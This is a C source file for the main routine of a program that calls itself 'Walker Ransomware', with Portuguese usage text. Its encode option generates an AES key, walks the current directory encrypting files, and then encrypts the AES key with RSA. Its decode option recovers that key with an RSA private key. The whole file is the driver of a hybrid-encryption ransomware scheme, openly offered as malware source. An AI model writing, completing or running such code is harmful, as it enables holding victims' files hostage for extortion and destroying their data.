#include <stdio.h>
#include <unistd.h>
#include <getopt.h>
#include "./FileHandler/FileHandler.h"
#include "../src/encryption/RSA/RSA.h"
#include "../src/encryption/AES/AES.h"

void print_usage() {
    printf("Walker Ransomware - Uso:\n");
    printf("  -e, --encode     Criptografa arquivos do diretório atual\n");
    printf("  -d, --decode     Descriptografa arquivos com chave privada\n");
    printf("  -h, --help       Exibe esta mensagem de ajuda\n");
}

int main(int argc, char *argv[]) {
    int opt;
    int option_index = 0;
    int action = -1;

    static struct option long_options[] = {
        {"encode", no_argument, 0, 'e'},
        {"decode", no_argument, 0, 'd'},
        {"help",   no_argument, 0, 'h'},
        {0, 0, 0, 0}
    };

    unsigned char aes_key[AES_KEY_SIZE];

    while ((opt = getopt_long(argc, argv, "edh", long_options, &option_index)) != -1) {
        switch (opt) {
            case 'e':
                action = 0;
                break;
            case 'd':
                action = 1;
                break;
            case 'h':
            default:
                print_usage();
                return 0;
        }
    }

    if (action == 0) {
        if (AES_createKey(aes_key, AES_KEY_SIZE) != 0) {
            return 1;
        }
        walk("./", action, aes_key);
        RSA_encrypt(aes_key, AES_KEY_SIZE); // Pass the key to be encrypted
    } else if (action == 1) {
        if (RSA_decrypt(aes_key, AES_KEY_SIZE) != 0) {
            fprintf(stderr, "Could not decrypt the AES key. Aborting.\n");
            return 1;
        }
        walk("./", action, aes_key);
    }

    return 0;
}
